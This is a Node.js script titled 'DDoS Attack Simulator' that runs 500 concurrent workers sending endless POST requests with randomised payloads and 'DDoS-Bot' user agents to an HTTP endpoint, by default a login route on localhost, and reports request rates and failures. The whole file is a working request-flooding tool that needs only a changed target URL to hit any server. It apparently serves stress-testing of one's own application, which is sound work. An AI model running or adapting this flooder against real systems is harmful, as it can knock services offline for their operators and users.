/**
 * DDoS Attack Simulator
 * Simulates a Distributed Denial of Service attack with high-volume requests
 */

const http = require("http");

// Configuration
const TARGET_URL = "http://localhost:4000";
const TARGET_PATH = "/api/auth/login"; // or any endpoint
const CONCURRENT_CONNECTIONS = 500; // Number of simultaneous connections
const TOTAL_REQUESTS = 0; // Total requests to send (0 = unlimited, runs until Ctrl+C)
const ATTACK_DURATION = 0; // seconds (0 = unlimited, runs until Ctrl+C)

// Statistics
let stats = {
	totalRequests: 0,
	successfulRequests: 0,
	failedRequests: 0,
	startTime: null,
	endTime: null,
	responseTimeSum: 0,
};

let attackActive = true;

/**
 * Parse URL
 */
function parseUrl(urlString) {
	const url = new URL(urlString);
	return {
		hostname: url.hostname,
		port: url.port || 80,
		path: TARGET_PATH,
	};
}

/**
 * Send HTTP request
 */
function sendRequest() {
	return new Promise((resolve) => {
		const target = parseUrl(TARGET_URL);
		const startTime = Date.now();

		// Random payloads to make requests varied
		const payloads = [
			JSON.stringify({
				email: `user${Math.random()}@test.com`,
				password: "password",
			}),
			JSON.stringify({
				username: `user${Math.random()}`,
				data: "A".repeat(1000),
			}),
			JSON.stringify({ query: Math.random().toString(36) }),
		];

		const postData = payloads[Math.floor(Math.random() * payloads.length)];

		const options = {
			hostname: target.hostname,
			port: target.port,
			path: target.path,
			method: "POST",
			headers: {
				"Content-Type": "application/json",
				"Content-Length": Buffer.byteLength(postData),
				"User-Agent": `DDoS-Bot-${Math.floor(Math.random() * 10000)}`,
			},
		};

		const req = http.request(options, (res) => {
			res.on("data", () => {});
			res.on("end", () => {
				const responseTime = Date.now() - startTime;
				stats.totalRequests++;
				stats.successfulRequests++;
				stats.responseTimeSum += responseTime;
				resolve(true);
			});
		});

		req.on("error", () => {
			stats.totalRequests++;
			stats.failedRequests++;
			resolve(false);
		});

		req.setTimeout(5000, () => {
			req.destroy();
			stats.totalRequests++;
			stats.failedRequests++;
			resolve(false);
		});

		req.write(postData);
		req.end();
	});
}

/**
 * Print real-time statistics
 */
function printRealTimeStats() {
	const elapsed = ((Date.now() - stats.startTime) / 1000).toFixed(1);
	const requestsPerSec = (stats.totalRequests / elapsed).toFixed(2);
	const avgResponseTime =
		stats.successfulRequests > 0
			? (stats.responseTimeSum / stats.successfulRequests).toFixed(2)
			: 0;

	process.stdout.write(
		`\rRequests: ${stats.totalRequests} | Success: ${stats.successfulRequests} | ` +
			`Failed: ${stats.failedRequests} | Rate: ${requestsPerSec} req/s | ` +
			`Avg Response: ${avgResponseTime}ms | Time: ${elapsed}s`
	);
}

/**
 * Print final statistics
 */
function printFinalStats() {
	const duration = ((stats.endTime - stats.startTime) / 1000).toFixed(2);
	const requestsPerSec = (stats.totalRequests / duration).toFixed(2);
	const avgResponseTime =
		stats.successfulRequests > 0
			? (stats.responseTimeSum / stats.successfulRequests).toFixed(2)
			: 0;
	const successRate = (
		(stats.successfulRequests / stats.totalRequests) *
		100
	).toFixed(2);

	console.log("\n\n" + "=".repeat(70));
	console.log("DDoS ATTACK SIMULATION - FINAL RESULTS");
	console.log("=".repeat(70));
	console.log(`Target: ${TARGET_URL}${TARGET_PATH}`);
	console.log(`Duration: ${duration}s`);
	console.log(`Total Requests: ${stats.totalRequests}`);
	console.log(`Successful: ${stats.successfulRequests}`);
	console.log(`Failed: ${stats.failedRequests}`);
	console.log(`Success Rate: ${successRate}%`);
	console.log(`Requests/sec: ${requestsPerSec}`);
	console.log(`Average Response Time: ${avgResponseTime}ms`);
	console.log("=".repeat(70));
}

/**
 * Worker function - keeps sending requests
 */
async function attackWorker() {
	while (
		attackActive &&
		(TOTAL_REQUESTS === 0 || stats.totalRequests < TOTAL_REQUESTS)
	) {
		await sendRequest();
	}
}

/**
 * Main attack function
 */
async function runDDoSAttack() {
	console.log("=".repeat(70));
	console.log("DDoS ATTACK SIMULATOR");
	console.log("=".repeat(70));
	console.log(`Target: ${TARGET_URL}${TARGET_PATH}`);
	console.log(`Concurrent Connections: ${CONCURRENT_CONNECTIONS}`);
	console.log(
		`Total Requests: ${TOTAL_REQUESTS === 0 ? "Unlimited" : TOTAL_REQUESTS}`
	);
	console.log(
		`Duration: ${ATTACK_DURATION === 0 ? "Unlimited" : ATTACK_DURATION + "s"}`
	);
	console.log("=".repeat(70));
	console.log("\nStarting attack...\n");

	stats.startTime = Date.now();

	// Set duration timer if specified
	if (ATTACK_DURATION > 0) {
		setTimeout(() => {
			attackActive = false;
		}, ATTACK_DURATION * 1000);
	}

	// Start real-time stats display
	const statsInterval = setInterval(() => {
		if (attackActive) {
			printRealTimeStats();
		} else {
			clearInterval(statsInterval);
		}
	}, 100);

	// Launch workers
	const workers = [];
	for (let i = 0; i < CONCURRENT_CONNECTIONS; i++) {
		workers.push(attackWorker());
	}

	// Wait for all workers to finish
	await Promise.all(workers);

	stats.endTime = Date.now();
	clearInterval(statsInterval);
	printFinalStats();
}

// Handle Ctrl+C gracefully
process.on("SIGINT", () => {
	console.log("\n\nAttack interrupted by user.");
	attackActive = false;
	stats.endTime = Date.now();
	setTimeout(() => {
		printFinalStats();
		process.exit(0);
	}, 500);
});

// Run the attack
runDDoSAttack().catch((error) => {
	console.error("Error during attack:", error);
	process.exit(1);
});
